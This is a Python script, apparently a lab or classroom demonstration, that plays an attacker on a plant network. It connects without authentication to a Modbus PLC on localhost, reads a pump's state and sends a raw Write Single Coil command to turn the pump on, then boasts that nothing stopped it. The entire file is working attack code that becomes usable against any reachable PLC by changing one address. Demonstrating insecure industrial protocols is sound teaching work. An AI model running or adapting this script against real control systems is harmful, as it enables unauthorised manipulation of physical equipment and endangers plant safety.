#!/usr/bin/env python3
"""
attacker.py - Pretends to be an attacker who reached the plant network.

It connects to the PLC with NO password and turns the pump ON, using a
real Modbus 'Write Single Coil' command. Pure Python, no libraries.
"""
import socket, time

TARGET, PORT = "127.0.0.1", 502

def frame(txn, pdu):
    length = (1 + len(pdu)).to_bytes(2, "big")   # unit id + pdu
    return txn.to_bytes(2, "big") + b"\x00\x00" + length + b"\x01" + pdu

def read_pump(sock):
    sock.sendall(frame(1, bytes([0x01]) + (0).to_bytes(2,"big") + (1).to_bytes(2,"big")))
    resp = sock.recv(1024)
    return resp[-1] & 1          # last byte holds the coil bits

def main():
    print(f"[attacker] connecting to PLC at {TARGET}:{PORT} (no password needed)...")
    s = socket.socket(); s.connect((TARGET, PORT))

    print(f"[attacker] pump is currently: {'ON' if read_pump(s) else 'OFF'}")

    print("[attacker] sending command: WRITE SINGLE COIL 0 = ON")
    # FC5, address 0, value 0xFF00 (ON)
    s.sendall(frame(2, bytes([0x05]) + (0).to_bytes(2,"big") + bytes([0xFF,0x00])))
    s.recv(1024)
    time.sleep(0.3)

    print(f"[attacker] pump is now: {'ON' if read_pump(s) else 'OFF'}")
    print("[attacker] done. I never logged in. Nothing stopped me.")
    s.close()

if __name__ == "__main__":
    main()
